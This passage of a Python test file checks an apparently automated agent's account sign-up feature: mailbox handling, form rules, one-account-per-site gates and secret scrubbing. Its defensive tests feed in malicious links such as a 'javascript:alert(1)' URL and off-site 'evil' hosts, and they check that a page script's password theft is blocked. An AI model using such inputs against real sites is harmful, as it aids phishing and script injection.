        return "OK", [b""]

    def select(self, box, readonly=False):
        assert readonly
        return "OK", [str(len(self.messages)).encode()]

    def response(self, code):
        if code == "UIDNEXT" and FakeImap.uidnext:
            return code, [str(FakeImap.uidnext).encode()]
        return code, [None]

    def uid(self, cmd, *args):
        import imaplib
        if FakeImap.fail == cmd.lower():
            raise (imaplib.IMAP4.abort("connection dropped") if cmd == "SEARCH" else OSError("reset"))
        if cmd == "SEARCH":
            q = args[-1]
            FakeImap.searches.append(q)
            ids = sorted(self.messages)
            if q == "*":
                ids = ids[-1:]
            elif q.startswith("UID "):
                lo = int(q.split()[1].split(":")[0])
                ids = [i for i in ids if i >= lo] or ids[-1:]           # n:* returns the last one when n > max
            return "OK", [" ".join(map(str, ids)).encode()]
        if cmd == "FETCH":
            return "OK", [(b"1 (BODY[] {n}", self.messages[int(args[0])]), b")"]
        raise AssertionError(cmd)

    def logout(self):
        return "BYE", [b""]


def mime(subject: str, text: str, page: str) -> bytes:
    m = email.message.EmailMessage()
    m["Subject"], m["From"], m["To"] = subject, "noreply@shop.localhost", "me@mail.example.org"
    m.set_content(text)
    m.add_alternative(page, subtype="html")
    return m.as_bytes()


def test_the_own_mailbox_reads_only_new_messages_over_imap(monkeypatch):
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-mail-pw-1", mail={"imap": "imap.mail.example.org"}))
    FakeImap.messages, FakeImap.logins, FakeImap.fail = {7: mime("old", "old", "<p>old</p>")}, [], ""
    FakeImap.uidnext, FakeImap.searches = None, []
    monkeypatch.setattr(signup.OwnMailbox, "imap_factory", FakeImap)
    known: list = []
    p = signup.provider_for("own", tor=False, remember=lambda value, kind: known.append(value))
    assert "FAKE-mail-pw-1" in known
    box = p.create(None)
    assert (box.address, box.since, box.entry) == ("me@mail.example.org", "7", "mail")
    assert p.list_ids(None, box) == []                            # the old message is not new
    FakeImap.messages[8] = mime("Confirm", "Confirm: https://shop.localhost/confirm?t=abc",
                                '<a href="https://shop.localhost/confirm?t=abc">Confirm</a>')
    assert p.list_ids(None, box) == ["8"]
    m = p.read(None, box, "8")
    assert m.subject == "Confirm" and signup.confirmation_link(m, ("shop.localhost",)) == \
        "https://shop.localhost/confirm?t=abc"
    FakeImap.fail = "login"
    with pytest.raises(signup.MailboxError, match="could not be opened.*user name and password"):
        p.list_ids(None, box)
    FakeImap.fail = "connect"
    with pytest.raises(signup.MailboxError, match="could not be reached over IMAP"):
        p.list_ids(None, box)


def test_the_own_mailbox_is_never_used_with_tor_on_and_needs_a_marked_entry():
    with pytest.raises(signup.MailboxRefused, match="cannot go through Tor"):
        signup.provider_for("own", tor=True, remember=lambda value, kind: None)
    with pytest.raises(signup.MailboxError, match="no vault entry is marked as your mailbox.*--mailbox-imap"):
        signup.provider_for("own", tor=False, remember=lambda value, kind: None)
    assert signup.PROVIDERS["mailtm"].tor_ok and not signup.PROVIDERS["own"].tor_ok


# -- the rules, without a browser ---------------------------------------------------------------------------------

def F(k, type_="text", ac="", names=(), form=(0, 0), required=False):
    return signin.Field(k=k, type=type_, autocomplete=ac, names=tuple(names), form=form, required=required)


def X(k, kind="checkbox", names=(), form=(0, 0), required=False):
    return signin.Box(k=k, kind=kind, names=tuple(names), form=form, required=required)


def S(fields, boxes=()):
    return signin.Survey(url="https://shop.example/join", fields=list(fields), boxes=list(boxes))


def test_the_sign_up_field_rules():
    p = signup.plan(S([F("e", "email", names=["Email"]), F("p", "password", ac="new-password"),
                       F("c", "password", names=["Repeat password"]), F("u", names=["Username"]),
                       F("d", names=["Display name"]), F("q", "search", names=["Search"], form=(0, 1))]),
                    terms_ok=False)
    assert p.problem is None and not p.asked
    assert {r: [f.k for f in fs] for r, fs in p.roles.items()} == \
        {"email": ["e"], "password": ["p"], "confirm": ["c"], "username": ["u"]}
    assert p.anchor.k == "c"
    p = signup.plan(S([F("e", names=["E-mail address"]), F("e2", names=["Confirm e-mail"]), F("p", "password")]),
                    terms_ok=False)
    assert [f.k for f in p.roles["email"]] == ["e", "e2"]
    # what Scout cannot fill truthfully, when required: by attribute, by '*', by wording
    p = signup.plan(S([F("e", "email"), F("p", "password"), F("n", names=["Full name *"]),
                       F("b", "date", names=["Date of birth"], required=True), F("o", names=["Company"]),
                       F("t", "tel", names=["Phone (required)"])],
                      [X("s", "select", ["Country"], required=True), X("r", "checkbox", ["Newsletter"])]),
                    terms_ok=False)
    assert p.asked == ["Full name", "Date of birth", "Phone (required)", "Country"]
    p = signup.plan(S([F("e", "email"), F("p", "password")], [X("t", names=["I accept the Terms of Use"])]),
                    terms_ok=False)
    assert p.terms_blocked and [b.k for b in p.terms] == ["t"]
    assert not signup.plan(S([F("e", "email"), F("p", "password")], [X("t", names=["I agree"])]),
                           terms_ok=True).terms_blocked
    for fields, why in [([F("e", "email")], "no sign-up form"),
                        ([F("e", "email"), F("p", "password", ac="current-password")], "sign-in form"),
                        ([F("u", names=["Username"]), F("p", "password")], "no e-mail address"),
                        ([F("p", "password", form=(0, 0)), F("q", "password", form=(0, 1))], "several forms"),
                        ([F("e", "email"), *(F(k, "password") for k in "abc")], "more than two")]:
        assert why in signup.plan(S(fields), terms_ok=True).problem


def B(k, names=("Create account",), submitter=True, form=(0, 0)):
    return signin.Button(k=k, names=tuple(names), submitter=submitter, form=form, action=None)


def test_the_submit_rules():
    anchor = F("p", "password")
    assert signup.submit_for(anchor, [B("g", ("Sign up with Google",)), B("s")])[0].k == "s"
    assert signup.submit_for(anchor, [B("x", ("Register",), submitter=False)])[0].k == "x"
    assert signup.submit_for(anchor, [B("o", ("OK",))])[0].k == "o"               # the only submitter, by place
    assert signup.submit_for(anchor, [B("i", ("Sign in",))]) == (None, "Scout cannot tell which button of the "
                                                                       "form signs up")
    assert signup.submit_for(anchor, []) == (None, None)                          # requestSubmit


def facts(**kw) -> signup.AfterFacts:
    base = dict(captcha=False, address_error=False, limit_error=False, exists_error=False, error=False,
                code_field=False, check_mail=False, password_field=False, same_site=True)
    return signup.AfterFacts(**{**base, **kw})


def test_every_page_rule_is_reachable_and_ends_in_a_known_outcome():
    cases = [facts(captcha=True), facts(address_error=True, error=True), facts(limit_error=True),
             facts(exists_error=True), facts(error=True, password_field=True), facts(code_field=True),
             facts(check_mail=True, password_field=True), facts(password_field=True), facts(same_site=False),
             facts()]
    assert [signup.after_submit(f) for f in cases] == list(signup.PAGE_RULES)
    assert {r.outcome for r in signup.PAGE_RULES} <= set(signup.OUTCOMES) | {signup.ACCEPTED}
    assert set(signup.OUTCOMES) == {"confirmed", "rejected-address", "captcha", "needs-person", "unconfirmed",
                                    "failed"}
    assert signup.outcome_of("made-up").name == "failed"


@pytest.mark.parametrize("text,words", [
    ("Disposable email addresses are not allowed.", "ADDRESS_WORDS"),
    ("Please use a different email address", "ADDRESS_WORDS"),
    ("This e-mail domain is not supported", "ADDRESS_WORDS"),
    ("Too many sign-ups. Try again later.", "LIMIT_WORDS"),
    ("Your account has been suspended", "LIMIT_WORDS"),
    ("An account with this email already exists", "EXISTS_WORDS"),
    ("We have sent you an email. Check your inbox", "CHECK_MAIL_WORDS"),
    ("This link has expired", "CONFIRM_FAILED_WORDS"),
])
def test_the_wordings(text, words):
    assert signup.new_phrases("", text, getattr(signup, words))
    assert not signup.new_phrases(text, text, getattr(signup, words))          # only what is new since the submit


def test_a_phrase_never_runs_across_two_sentences():
    text = "Too many sign-ups from your address. Your device has been blocked. Email"
    assert not signup.new_phrases("", text, signup.ADDRESS_WORDS)
    assert signup.new_phrases("", text, signup.LIMIT_WORDS)


def M(text: str = "", page: str = "", subject: str = "Welcome") -> signup.Message:
    return signup.Message(id="1", subject=subject, text=text, html=page)


def test_only_a_confirmation_link_on_the_site_is_chosen():
    d = ("shop.example",)
    assert signup.confirmation_link(M(page='<a href="https://evil.example/confirm?t=1">Confirm</a>'), d) is None
    assert signup.confirmation_link(M(page='<a href="https://shop.example.evil.net/c">Confirm</a>'), d) is None
    assert signup.confirmation_link(M(page='<a href="https://user@shop.example/c">Confirm</a>'), d) is None
    assert signup.confirmation_link(M(page='<a href="javascript:alert(1)">Confirm</a>'), d) is None
    page = ('<a href="https://shop.example/unsubscribe?t=1">Confirm unsubscribe</a> '
            '<a href="https://shop.example/help">Help</a> <a href="https://www.shop.example/a?t=2&amp;x=1">Activate</a>')
    assert signup.confirmation_link(M(page=page), d) == "https://www.shop.example/a?t=2&x=1"
    one = M(text="Please confirm your address: https://shop.example/k/abcdef.")
    assert signup.confirmation_link(one, d) == "https://shop.example/k/abcdef"
    assert signup.confirmation_link(M(text="Hello https://shop.example/k/1 and https://shop.example/k/2",
                                      subject="confirm"), d) is None       # two links, neither says confirm
    assert signup.confirmation_link(M(text="Your order: https://shop.example/o/1"), d) is None


def test_generated_values():
    pw = signup.make_password()
    assert len(pw) == signup.PASSWORD_LENGTH and len({signup.make_password() for _ in range(5)}) == 5
    assert re.search(r"[a-z]", pw) and re.search(r"[A-Z]", pw) and re.search(r"\d", pw) and \
        re.search(r"[" + re.escape(signup.SYMBOLS) + r"]", pw)
    n = signup.make_name()
    assert re.fullmatch(r"[a-z][a-z0-9]*\d", n)
    assert signup.secret_parts("https://shop.example/c/abcdefghijklmnop?t=0123456789abc&x=1") == \
        ["0123456789abc"]                                   # F5: a plain lower-case word is no token
    assert signup.entry_name("shop.example", {"shop.example"}) == "shop.example-2"


# -- the settings and the checks before anything --------------------------------------------------------------------

def check(url_: str = "https://shop.example/join", site_: str = "shop.example", *, tor=False, state=None):
    return signup.check(site_, url_, tor=tor, state=state or {}, store=v.Vault(), register=signup.Register(),
                        remember=lambda value, kind: None)


def test_the_checks_before_anything(monkeypatch):
    domain, r, p = check()                                                    # nothing excluded: allowed
    assert (domain, r) == ("shop.example", None) and isinstance(p, signup.MailTm)
    assert check("https://elsewhere.example/", "elsewhere.example")[1] is None      # any site
    assert check("https://join.shop.example/x")[1] is None                   # a subdomain of the site
    off = check("https://shop.example.evil.net/")[1]
    assert "not on shop.example" in off.reason and off.gate == "signup-domain"
    plain = check("http://shop.example/join")[1]
    assert "plain http" in plain.reason and plain.gate == "signup-domain"
    assert check(site_="")[1].reason.startswith("sign_up needs the site's domain")
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", "bank.example, accounts.shop.example")
    for url_, site_ in [("https://bank.example/join", "bank.example"),
                        ("https://www.bank.example/join", "www.bank.example"),          # a subdomain of a listed one
                        ("https://accounts.shop.example/signup", "shop.example"),       # the page on a listed one
                        ("https://accounts.shop.example/signup", "accounts.shop.example")]:
        r = check(url_, site_)[1]
        assert r is not None and r.gate == "signup-excluded" and "SCOUT_SIGNUP_EXCLUDE lists" in r.reason, url_
    assert check()[1] is None                                                 # its parent's other pages are not
    assert check("https://bankexample.org/", "bankexample.org")[1] is None   # a neighbour by name is not
    tried = {"sign_ups": [{"site": "shop.example", "outcome": "failed", "reason": "x"}]}
    assert check(state=tried)[1].gate == "signup-once"
    monkeypatch.setenv("SCOUT_SIGNUP_MAILBOX", "carrier-pigeon")
    assert "SCOUT_SIGNUP_MAILBOX" in check()[1].reason and "mailtm or own" in check()[1].reason
    monkeypatch.setenv("SCOUT_SIGNUP_MAILBOX", "")
    monkeypatch.setenv("SCOUT_SIGNUP_ACCEPT_TERMS", "sure")
    assert "SCOUT_SIGNUP_ACCEPT_TERMS" in check()[1].reason
    monkeypatch.setenv("SCOUT_SIGNUP_ACCEPT_TERMS", "")
    for bad in ("com", "bank.example, not a domain", "*.bank.example", "co.uk"):
        monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", bad)
        r = check()[1]
        assert r.gate == "signup-setup" and "SCOUT_SIGNUP_EXCLUDE" in r.reason and "cannot be used" in r.reason
        assert "Fix:" in r.reason


def test_one_account_per_site_in_the_vault_and_the_register(monkeypatch):
    v.Vault().add(v.make_entry("shop", domains=["login.shop.example"], username="me@x.example", password="FAKE-pw"))
    r = check()[1]
    assert r.gate == "signup-once" and "use sign_in" in r.reason
    v.Vault().remove("shop")
    reg = signup.Register()
    assert reg.claim("shop.example", task="t1", entry="shop.example") is None
    assert "did not finish" in check()[1].reason                     # pending: never a second one
    assert "did not finish" in reg.claim("shop.example", task="t2", entry="shop.example")
    reg.finish("shop.example", "failed", submitted=False, reason="no form", task="t1")
    assert check()[1] is None                                         # a clean failure before a submit
    reg.finish("shop.example", "failed", submitted=True, reason="the site showed an error", task="t1")
    assert "turned down by the site" in check()[1].reason
    assert reg.remove("shop.example") == ["shop.example"] and check()[1] is None


def test_the_register_keeps_loading_and_fails_closed(monkeypatch):
    reg = signup.Register()
    reg.path.parent.mkdir(parents=True, exist_ok=True)
    # an older or newer register: unknown fields and a missing `submitted` are kept, and block
    reg.path.write_text(json.dumps({"sites": {"shop.example": {"outcome": "confirmed", "future": 1}},
                                    "written_by": "a newer Scout"}))
    assert "already signed up" in check()[1].reason
    reg.finish("other.example", "failed", submitted=False)
    raw = json.loads(reg.path.read_text())
    assert raw["written_by"] == "a newer Scout" and raw["sites"]["shop.example"]["future"] == 1
    assert raw["version"] == signup.REGISTER_VERSION and oct(reg.path.stat().st_mode & 0o777) == "0o600"
    reg.path.write_text("{not json")
    r = check()[1]
    assert "cannot be read" in r.reason and "Fix:" in r.reason and r.gate == "signup-setup"
    reg.path.write_text(json.dumps({"sites": ["shop.example"]}))
    assert "not in a shape Scout knows" in check()[1].reason


def test_the_signups_commands(monkeypatch, capsys):
    from scout import cli
    reg = signup.Register()
    reg.claim("shop.example", task="t1", entry="shop.example")
    reg.finish("shop.example", "confirmed", submitted=True, task="t1", entry="shop.example")
    assert cli.main(["signups", "list"]) == 0
    out = capsys.readouterr().out
    assert "shop.example  confirmed" in out and "no second sign-up" in out
    assert cli.main(["signups", "remove", "nowhere.example"]) == 1
    assert cli.main(["signups", "remove", "shop.example"]) == 0 and reg.entries() == {}


# -- the vault entries sign_up writes -------------------------------------------------------------------------------

def test_vault_entries_with_sign_up_marks_and_mailboxes():
    e = v.make_entry("mail", domains=["mail.example.org"], username="me", password="FAKE-pw-2",
                     mail={"imap": "imap.mail.example.org:993", "address": "me@mail.example.org"})
    assert e.is_mailbox and "me@mail.example.org" not in repr(e) and "hidden" in repr(e)
    with pytest.raises(v.VaultError, match="e-mail address"):
        v.make_entry("m", domains=["mail.example.org"], username="me", password="x", mail={"imap": "imap.x.org"})
    with pytest.raises(v.VaultError, match="IMAP server"):
        v.make_entry("m", domains=["mail.example.org"], username="me@x.org", password="x", mail={"imap": "a b"})
    store = v.Vault()
    store.add(e)
    made = v.Entry(site="shop.example", domains=("shop.example",), username="u@mailbox.example",
                   password="FAKE-pw-3", signup="pending", mail={"provider": "mailtm", "token": "FAKE-tok"})
    store.add(made)
    assert store.mailbox().site == "mail"
    back = store.get("shop.example")
    assert back.signup == "pending" and back.mail["token"] == "FAKE-tok"
    assert "FAKE-tok" not in repr(back) and "signup='pending'" in repr(back)
    # an entry written before S5 (no signup, no mail) still loads
    old = v.Entry.from_dict("old", {"domains": ["old.example"], "username": "u", "password": "p"})
    assert (old.signup, old.mail, old.is_mailbox) == ("", {}, False)
    with pytest.raises(v.VaultError, match="malformed mailbox details"):
        v.Entry.from_dict("bad", {"domains": ["b.example"], "username": "u", "password": "p", "mail": ["x"]})
    store.add(v.make_entry("mail2", domains=["mail2.example.org"], username="me@mail2.example.org", password="x",
                           mail={"imap": "imap.mail2.example.org"}))
    with pytest.raises(v.VaultError, match="several vault entries are marked as the mailbox"):
        store.mailbox()


# -- review fixes (F1-F10, I1) and the reversal ---------------------------------------------------------------------

from test_v2_stage1 import paused_task, stub_scout  # noqa: E402,F401 - stub_scout is a fixture


def test_the_retired_allowlist_has_no_effect_and_run_and_resume_say_so(stub_scout, monkeypatch, capsys):  # noqa: F811
    monkeypatch.setenv("SCOUT_SIGNUP_DOMAINS", "shop.example")
    assert scout.cli.main(["run", "--no-tor", "find papers"]) == 0
    assert "SCOUT_SIGNUP_DOMAINS no longer has any effect" in capsys.readouterr().out
    rec = paused_task(approvals="auto")
    assert scout.cli.main(["resume", rec.id]) == 0
    assert "SCOUT_SIGNUP_DOMAINS no longer has any effect" in capsys.readouterr().out
    assert check("https://elsewhere.example/", "elsewhere.example")[1] is None      # it limits nothing
    monkeypatch.setenv("SCOUT_SIGNUP_DOMAINS", "")
    assert signup.retired_domains_note() is None


def write_register(sites: dict) -> None:
    """A register as an older Scout (or a crash) could have left it."""
    reg = signup.Register()
    reg.path.parent.mkdir(parents=True, exist_ok=True)
    reg.path.write_text(json.dumps({"version": 1, "sites": sites}))


def test_a_clean_failure_on_a_subdomain_never_shadows_a_parent_that_blocks():
    """F1, probe 1: the most specific entry used to decide alone; now any entry of the site that blocks, blocks."""
    write_register({"shop.example": {"outcome": "confirmed", "submitted": True, "at": 1.0, "entry": "shop.example"},
                    "join.shop.example": {"outcome": "failed", "submitted": False, "at": 2.0}})
    r = check("https://join.shop.example/x", "join.shop.example")[1]
    assert r.gate == "signup-once" and "already signed up on shop.example" in r.reason
    assert "already signed up on shop.example" in signup.Register().claim("join.shop.example", task="t2",
                                                                          entry="join.shop.example")
    assert register()["shop.example"]["outcome"] == "confirmed" and \
        register()["join.shop.example"]["outcome"] == "failed"              # nothing was written


def test_sibling_subdomains_are_one_site_for_the_one_account_rule():
    """F2, probe 2: www. and accounts. share a registrable domain: one site, in the register, the vault and the
    task's own attempts. Credentials still match by sitematch's exact rule."""
    write_register({"www.shop.example": {"outcome": "confirmed", "submitted": True, "at": 1.0}})
    r = check("https://accounts.shop.example/signup", "accounts.shop.example")[1]
    assert r.gate == "signup-once" and "www.shop.example" in r.reason
    assert signup.Register().claim("accounts.shop.example", task="t2", entry="x") is not None
    signup.Register().remove("www.shop.example")
    v.Vault().add(v.make_entry("shop", domains=["www.shop.example"], username="me@x.example", password="FAKE-pw"))
    r = check("https://accounts.shop.example/signup", "accounts.shop.example")[1]
    assert r.gate == "signup-once" and "use sign_in" in r.reason
    assert v.Vault().entry_for_url("https://accounts.shop.example/") is None      # credentials: exact rule
    v.Vault().remove("shop")
    tried = {"sign_ups": [{"site": "www.shop.example", "outcome": "failed", "reason": "x"}]}
    assert check("https://accounts.shop.example/signup", "accounts.shop.example", state=tried)[1].gate == \
        "signup-once"
    assert check("https://accounts.shop.example/signup", "accounts.shop.example")[1] is None
    assert check("https://shop.example.org/join", "shop.example.org")[1] is None   # another registrable domain
    assert signup.same_site("www.shop.example", "accounts.shop.example")
    assert not signup.same_site("shop.example", "shop.example.org") and not signup.same_site("", "")


def test_a_claim_removes_every_clean_failure_of_the_site_and_nothing_else():
    write_register({"shop.example": {"outcome": "failed", "submitted": False, "at": 1.0},
                    "join.shop.example": {"outcome": "failed", "submitted": False, "at": 2.0},
                    "other.example": {"outcome": "failed", "submitted": False, "at": 3.0}})
    assert signup.Register().claim("accounts.shop.example", task="t1", entry="accounts.shop.example") is None
    assert set(register()) == {"accounts.shop.example", "other.example"}
    assert register()["accounts.shop.example"]["outcome"] == "pending"


@pytest.mark.parametrize("path,outcome,why,mark", [
    ("/signup-goto", "unconfirmed", "did not open", "pending"),
    ("/signup-404", "failed", "HTTP 404", "failed"),
    ("/signup-500", "unconfirmed", "HTTP 500", "pending"),
    ("/signup-code", "unconfirmed", "asks for a code", "pending"),
    ("/signup-err", "failed", "shows an error", "failed"),
    ("/signup-classerr", "unconfirmed", "error box", "pending"),      # N3: an error box by its class only
])
def test_a_confirmation_scout_is_unsure_of_is_never_confirmed(site, fills, monkeypatch, path, outcome, why, mark):
    """F3: the confirmation link's page is checked: it did not open, a 4xx, a 5xx, a code still asked for, an
    error on the page."""
    if path == "/signup-goto":
        from scout.browser.agent_tools import BrowserRunner
        orig = BrowserRunner._goto

        async def failing(self, u):
            if "/confirm" in u:
                return {"error": "could not open it: Error: net::ERR_CONNECTION_RESET"}
            return await orig(self, u)
        monkeypatch.setattr(BrowserRunner, "_goto", failing)
    rec = task([("browser_open", {"url": url(site, path)}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False
    done = rec.state["sign_ups"][-1]
    assert done["outcome"] == outcome and why in done["reason"], done
    assert register()["shop.localhost"]["outcome"] == outcome
    assert v.Vault().get("shop.localhost").signup == mark
    assert (rec.status == "needs_human") == (outcome == "unconfirmed")


def test_only_a_safe_confirmation_link_is_chosen_and_every_text_of_a_link_counts():
    """F4, probes 4a and 4b."""
    d = ("shop.example",)
    # 4a: an unsubscribe anchor whose address is also a bare URL in the text (and says confirm): never chosen
    page = '<a href="https://shop.example/confirm?t=Ab12Cd34Ef56">Unsubscribe</a>'
    text = "Please confirm your address: https://shop.example/confirm?t=Ab12Cd34Ef56"
    assert signup.confirmation_link(M(text=text, page=page), d) is None
    two = ('<a href="https://shop.example/c/Ab12Cd34Ef56">Confirm your account</a> '
           '<a href="https://shop.example/c/Ab12Cd34Ef56">Not you? Report it</a>')
    assert signup.confirmation_link(M(page=two), d) is None
    # 4b: plain http only on a loopback host (signin.url_problem)
    assert signup.confirmation_link(M(page='<a href="http://shop.example/confirm?t=1">Confirm</a>'), d) is None
    assert signup.confirmation_link(M(page='<a href="http://shop.localhost:8080/confirm?t=1">Confirm</a>'),
                                    ("shop.localhost",)) == "http://shop.localhost:8080/confirm?t=1"
    # an href's references are decoded once (by the parser), never twice
    amp = M(page='<a href="https://shop.example/confirm?t=a&amp;amp;b=1">Confirm</a>')
    assert signup.confirmation_link(amp, d) == "https://shop.example/confirm?t=a&amp;b=1"
    # each link once, with every text it has; a bare URL adds none
    m = M(text="Confirm: https://shop.example/c/1", page='<a href="https://shop.example/c/1">Confirm</a> '
          '<a href="https://shop.example/c/1">here</a> https://shop.example/c/1')
    assert signup.links_in(m) == [("https://shop.example/c/1", ("Confirm", "here"))]


def test_signups_mail_prints_each_link_once(mailbox, capsys):
    from scout.net import http_client
    with http_client(False) as c:
        box = FakeMailTm(ctx()).create(c)
    deliver(box.address, "Confirm your account", "Confirm: https://shop.example/c/Ab12Cd34Ef56",
            '<a href="https://shop.example/c/Ab12Cd34Ef56">Confirm</a> <a href="https://elsewhere.example/x">x</a>')
    v.Vault().add(v.Entry(site="shop.example", domains=("shop.example",), username=box.address,
                          password="FAKE-pw-9", signup="pending", mail=box.to_dict()))
    signup.Register().claim("shop.example", task="t1", entry="shop.example")
    assert scout.cli.main(["signups", "mail", "shop.example"]) == 0
    out = capsys.readouterr().out
    assert out.count("https://shop.example/c/Ab12Cd34Ef56") == 1 and "elsewhere.example" not in out
    assert "1 message(s)" in out and f"address {box.address}" in out


def test_signups_mail_with_tor_unreachable_says_so_and_never_reads_directly(monkeypatch, capsys):
    """F9."""
    import scout.net
    v.Vault().add(v.Entry(site="shop.example", domains=("shop.example",), username="u@mailbox.example",
                          password="FAKE-pw-9", mail={"provider": "mailtm", "address": "u@mailbox.example",
                                                      "password": "FAKE-mpw", "token": "FAKE-tok"}))
    seen = []

    def no_tor(tor, **kw):
        seen.append(tor)
        raise scout.net.TorUnavailable("ssh tunnel to the Tor host did not open in time")
    monkeypatch.setattr(scout.net, "http_client", no_tor)
    assert scout.cli.main(["signups", "mail", "shop.example", "--tor"]) == 1
    err = capsys.readouterr().err
    assert "Tor is not reachable" in err and "Fix:" in err and seen == [True]


def test_vault_add_marks_the_own_mailbox_and_checks_it_before_asking(monkeypatch, capsys):
    """F9: --mailbox-address needs --mailbox-imap, and the mailbox fields are checked before any secret is asked."""
    import getpass
    asked = []
    monkeypatch.setattr(getpass, "getpass", lambda prompt="": asked.append(prompt) or "FAKE-mail-pw-1")
    base = ["vault", "add", "mail", "--domain", "mail.example.org"]
    assert scout.cli.main(base + ["--user", "me", "--mailbox-address", "me@mail.example.org"]) == 1
    assert asked == [] and "--mailbox-imap" in capsys.readouterr().err
    assert scout.cli.main(base + ["--user", "me@mail.example.org", "--mailbox-imap", "not a host"]) == 1
    assert asked == [] and "IMAP server" in capsys.readouterr().err
    assert scout.cli.main(base + ["--user", "me", "--mailbox-imap", "imap.mail.example.org"]) == 1
    assert asked == [] and "e-mail address" in capsys.readouterr().err
    assert v.Vault().entries() == {}
    assert scout.cli.main(base + ["--user", "me@mail.example.org", "--mailbox-imap", "imap.mail.example.org:993"]) == 0
    out = capsys.readouterr().out
    assert "marked as your mailbox" in out and len(asked) == 2 and "FAKE-mail-pw-1" not in out
    e = v.Vault().get("mail")
    assert e.is_mailbox and e.mail == {"imap": "imap.mail.example.org:993", "address": "me@mail.example.org"}


def test_a_resumed_task_scrubs_the_sign_up_secrets_again(tmp_path, monkeypatch):
    """F10/I1: a resumed task knows again what an earlier run's sign_up made: the account and the user's own
    mailbox it was read from."""
    from test_phase1 import FakeLLM, call, mock_client
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-own-pw-77", mail={"imap": "imap.mail.example.org"}))
    v.Vault().add(v.Entry(site="shop.example", domains=("shop.example",), username="zq81kx@mailbox.example",
                          password="FAKE-made-pw-88", signup="pending",
                          mail={"provider": "own", "address": "me@mail.example.org", "entry": "mail", "since": "7"}))
    rec = TaskRecord.create("Make an account on the shop site.", tor=False)
    rec.state["sign_ups"] = [{"site": "shop.example", "entry": "shop.example", "outcome": "unconfirmed",
                              "reason": "no message came", "submitted": True}]
    rec.status = "paused"
    rec.save()
    leak = "account zq81kx@mailbox.example with FAKE-made-pw-88; the mailbox FAKE-own-pw-77"
    out = scout.agent.Scout(TaskRecord.load(rec.id), llm=FakeLLM([[call("finish", report=leak)]]),
                            client_factory=mock_client, verify=False).run()
    text = "".join(f.read_text(errors="replace") for f in out.dir.rglob("*") if f.is_file()) + \
        json.dumps(out.messages)
    for secret in ("zq81kx@mailbox.example", "FAKE-made-pw-88", "FAKE-own-pw-77"):
        assert secret not in text


def test_a_form_that_submits_to_another_site_is_refused_before_anything_is_typed(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup-offsite")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False
    assert "signup-domain" in [h["gate"] for h in rec.denial_hints]
    assert fills == [] and Site.posts == [] and Site.evil == [] and Mail.accounts == {}
    assert signup.clean_failure(register()["shop.localhost"])


def test_a_form_that_submits_to_an_excluded_subdomain_is_refused(site, fills, monkeypatch):
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", "accounts.shop.localhost")
    rec = task([("browser_open", {"url": url(site, "/signup-to-accounts")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and "accounts.shop.localhost is excluded" in out["reason"]
    assert "signup-excluded" in [h["gate"] for h in rec.denial_hints]
    assert fills == [] and Site.posts == [] and Mail.accounts == {}


def test_a_script_that_sends_the_new_password_elsewhere_is_blocked(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup-leak")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and "another site" in out["reason"]
    assert "signup-domain" in [h["gate"] for h in rec.denial_hints]
    stolen = [e for e in Site.evil if "/steal" in e]
    assert all(e.endswith("p=") for e in stolen), "the password reached evil.localhost"


def test_only_token_like_parts_of_a_link_are_secrets():
    """F5, probe 5: words in a confirmation link's path or query are never registered as secrets (they would be
    scrubbed from every record and watched by the request guard)."""
    u = ("https://shop.example/account/email-confirmation/registration-complete/Confirm-Account"
         "?step=confirm-your-email&t=Ab12Cd34Ef56Gh78&k=AbCdEfGhIjKlMnOp#welcome-back-friend")
    assert signup.secret_parts(u) == ["Ab12Cd34Ef56Gh78", "AbCdEfGhIjKlMnOp"]
    assert signup.secret_parts("https://shop.example/c/0123456789abcdef#Zx9-Qw8-Er7-Ty6") == \
        ["0123456789abcdef", "Zx9-Qw8-Er7-Ty6"]
    assert not signup.token_like("short1") and not signup.token_like("verification_required")


def test_only_explicit_terms_boxes_are_terms():
    """F6, probe 6: marketing, newsletter, age and residency boxes are never terms: required, a person decides;
    optional, they stay unticked. A bare "I agree" is no terms box either."""
    boxes = [X("m", names=["I agree to receive marketing emails and accept the privacy policy"], required=True),
             X("n", names=["Send me the newsletter"]),
             X("a", names=["I am 18 years or older"], required=True),
             X("r", names=["I am a resident of the EU"], required=True),
             X("g", names=["I agree *"]),
             X("o", names=["I agree"]),
             X("t", names=["I accept the Terms of Use and the Privacy Policy"], required=True)]
    for ok in (True, False):
        p = signup.plan(S([F("e", "email"), F("p", "password")], boxes), terms_ok=ok)
        assert [b.k for b in p.terms] == ["t"] and p.terms_blocked is (not ok)
        assert p.asked == [signup.label(b) for b in boxes if b.k in "marg"]


def test_a_mailbox_answer_scout_cannot_read_fully_is_an_error(mailbox):
    """F7, probe 7a: mail.tm listing a message without an id, or a message with nothing in it."""
    from scout.net import http_client
    p = FakeMailTm(ctx())
    with http_client(False) as c:
        box = p.create(c)
        deliver(box.address, "Confirm", "text", "<p>x</p>")
        Mail.shape = "noid"
        with pytest.raises(signup.MailboxError, match="message without an id.*mailbox_check.py"):
            p.list_ids(c, box)
        Mail.shape = "empty"
        [mid] = p.list_ids(c, box)
        with pytest.raises(signup.MailboxError, match="no text, html or subject"):
            p.read(c, box, mid)


def test_the_own_mailbox_starts_from_uidnext_and_fails_closed(monkeypatch):
    """F7, probe 7b, and I1: SEARCH and FETCH failures are MailboxErrors with the cause and the fix; the start is
    UIDNEXT (or `UID SEARCH *`), never a search of every message."""
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-mail-pw-1", mail={"imap": "imap.mail.example.org"}))
